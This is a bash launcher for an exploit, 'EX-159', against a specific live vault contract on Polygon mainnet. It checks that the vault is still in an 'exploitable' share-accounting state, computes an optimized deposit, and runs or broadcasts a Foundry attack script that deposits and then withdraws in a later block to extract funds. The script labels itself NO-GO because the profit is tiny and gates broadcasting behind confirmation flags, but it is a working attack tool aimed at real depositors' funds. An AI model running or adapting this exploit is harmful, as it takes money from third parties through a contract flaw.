#!/usr/bin/env bash
# EX-159 guarded launcher (Polygon PoS, chain id 137). Default = DRY-RUN (no broadcast).
# NO-GO: max net ~3.2585 POL = ~$0.176 after gas/swap (<$5). Do not broadcast.
set -euo pipefail
cd "$(dirname "$0")"

MODE="--dry-run"
if [[ "${1:-}" == "--broadcast" ]]; then MODE="--broadcast"; elif [[ "${1:-}" == "--dry-run" || -z "${1:-}" ]]; then MODE="--dry-run"; else echo "Usage: $0 [--dry-run|--broadcast]" >&2; exit 2; fi

RPC_URL="${RPC_URL:?set RPC_URL to a Polygon mainnet RPC (chain id 137)}"
VAULT="0x8BA54959441124C315843057cA415DA0C815E161"
EXPECTED_HASH="0x42ddc99ca952606af7e494b0f2fe1033b15fb219f855f2a44bb126321046a23e"

cid="$(cast chain-id --rpc-url "$RPC_URL")"
[[ "$cid" == "137" ]] || { echo "ABORT: chain id=$cid expected 137 (Polygon)" >&2; exit 1; }
latest="$(cast block-number --rpc-url "$RPC_URL")"
codehash="$(cast keccak "$(cast code "$VAULT" --rpc-url "$RPC_URL")")"
[[ "$codehash" == "$EXPECTED_HASH" ]] || { echo "ABORT: vault codehash mismatch: $codehash" >&2; exit 1; }

read -r A D S < <(python3 - "$RPC_URL" "$VAULT" <<'PY'
import sys,json,urllib.request
from eth_abi import decode
rpc,addr=sys.argv[1],sys.argv[2]
def call(data):
 d={'jsonrpc':'2.0','id':1,'method':'eth_call','params':[{'to':addr,'data':data},'latest']}
 req=urllib.request.Request(rpc,data=json.dumps(d).encode(),headers={'Content-Type':'application/json','User-Agent':'audit-readonly'})
 return json.load(urllib.request.urlopen(req,timeout=20))['result']
A=int(call('0x01e1d114'),16)
vd=decode(['uint256','uint256','uint256'],bytes.fromhex(call('0xbe65d27a')[2:]))
print(A, vd[0], vd[2])
PY
)
paused="$(cast call "$VAULT" 'paused()(bool)' --rpc-url "$RPC_URL" | awk '{print $1}')"
lock="$(cast call "$VAULT" 'vaultConfig()(uint256,uint256,uint256,uint256,uint256,uint256,uint256,string)' --rpc-url "$RPC_URL" | sed -n '7p' | awk '{print $1}')"
lossy="$(cast call "$VAULT" 'lossyWrapper()(address)' --rpc-url "$RPC_URL" | awk '{print $1}')"

python3 - "$A" "$D" "$S" <<'PY' || exit 1
import sys
A,D,S=map(int,sys.argv[1:4])
print(f"vault totalAssets={A} totalDeposit={D} shares={S} ratio_A/D={(A/D if D else 'inf'):.6f} A>2D={A>2*D}")
if not (D>0 and A>2*D): print("ABORT: vault no longer in exploitable A>2D state"); sys.exit(1)
PY
[[ "$paused" == "false" ]] || { echo "ABORT: vault paused=$paused" >&2; exit 1; }
[[ "$lock" == "0" ]] || { echo "ABORT: lockPeriod=$lock expected 0" >&2; exit 1; }
[[ "${lossy,,}" == "0x0000000000000000000000000000000000000000" ]] || { echo "ABORT: lossyWrapper=$lossy expected zero" >&2; exit 1; }

echo "EX-159 preflight"
echo "  chain_id=137 latest_block=$latest vault=$VAULT codehash=$codehash"
echo "  totalAssets=$A totalDeposit=$D shares=$S paused=$paused lockPeriod=$lock lossyWrapper=$lossy"
echo '  NO-GO: optimized max net 3.258496826690254143 POL; live POL price USD 0.056021175; on-chain net ~$0.176 (<$5); deposit must be EOA and withdraw in a later block.'
echo "  OPTIMIZED_DEPOSIT_WEI=102808966677844410 (formula floor(D^2/(A-2D))); DESTROYED_DUST_LOSS bounded by fee 0.01%."

if [[ "$MODE" == "--dry-run" ]]; then
  DRY_RUN=1 OPERATION="${OPERATION:-deposit}" forge script script/EX159Attack.s.sol:EX159Attack --rpc-url "$RPC_URL" -vvvv
  echo "DRY-RUN complete. No transaction broadcast."
  exit 0
fi

: "${PRIVATE_KEY:?set PRIVATE_KEY env var for broadcast}"
[[ "${CONFIRM_BROADCAST:-}" == "YES_I_UNDERSTAND_EX159_NO_GO" ]] || { echo "ABORT: set CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX159_NO_GO" >&2; exit 1; }
[[ "${ACKNOWLEDGE_NO_GO:-}" == "YES_I_UNDERSTAND_SUB5_USD_SHARE_DESYNC" ]] || { echo "ABORT: set ACKNOWLEDGE_NO_GO=YES_I_UNDERSTAND_SUB5_USD_SHARE_DESYNC" >&2; exit 1; }
OPERATION="${OPERATION:-deposit}"
[[ "$OPERATION" == "deposit" || "$OPERATION" == "withdraw" ]] || { echo "ABORT: OPERATION must be deposit or withdraw" >&2; exit 1; }
SENDER="$(cast wallet address --private-key "$PRIVATE_KEY")"
SENDER_SHARES="$(cast call "$VAULT" 'getUserShares(address)(uint256)' "$SENDER" --rpc-url "$RPC_URL" | awk '{print $1}')"
if [[ "$OPERATION" == "withdraw" ]]; then
  [[ "$SENDER_SHARES" =~ ^[0-9]+$ ]] && (( SENDER_SHARES > 0 )) || { echo "ABORT: sender $SENDER has no vault shares" >&2; exit 1; }
  echo "WARNING: withdraw requires a strictly later block timestamp than deposit (deposit block timestamp + 0 < withdraw block timestamp)."
else
  BAL="$(cast balance "$SENDER" --rpc-url "$RPC_URL")"
  NEED="${DEPOSIT_WEI:-102808966677844410}"
  echo "  sender=$SENDER native_balance_wei=$BAL deposit_wei=$NEED"
  (( BAL >= NEED + 10000000000000000 )) || { echo "ABORT: sender balance insufficient for deposit + gas buffer" >&2; exit 1; }
fi
BROADCAST_RPC_URL="${BROADCAST_RPC_URL:-$RPC_URL}"
bcid="$(cast chain-id --rpc-url "$BROADCAST_RPC_URL")"
[[ "$bcid" == "137" ]] || { echo "ABORT: BROADCAST_RPC_URL chain id=$bcid != 137" >&2; exit 1; }
echo "  broadcasting operation=$OPERATION from $SENDER via $BROADCAST_RPC_URL (Polygon PoS public mempool; no canonical private mempool; use private relay/own node if available)"
DRY_RUN=0 OPERATION="$OPERATION" forge script script/EX159Attack.s.sol:EX159Attack --rpc-url "$BROADCAST_RPC_URL" --broadcast --slow -vvvv
echo "BROADCAST complete. If deposit, wait >=1 block and rerun with OPERATION=withdraw. If withdraw reverts, you were too early (strict timestamp lock)."
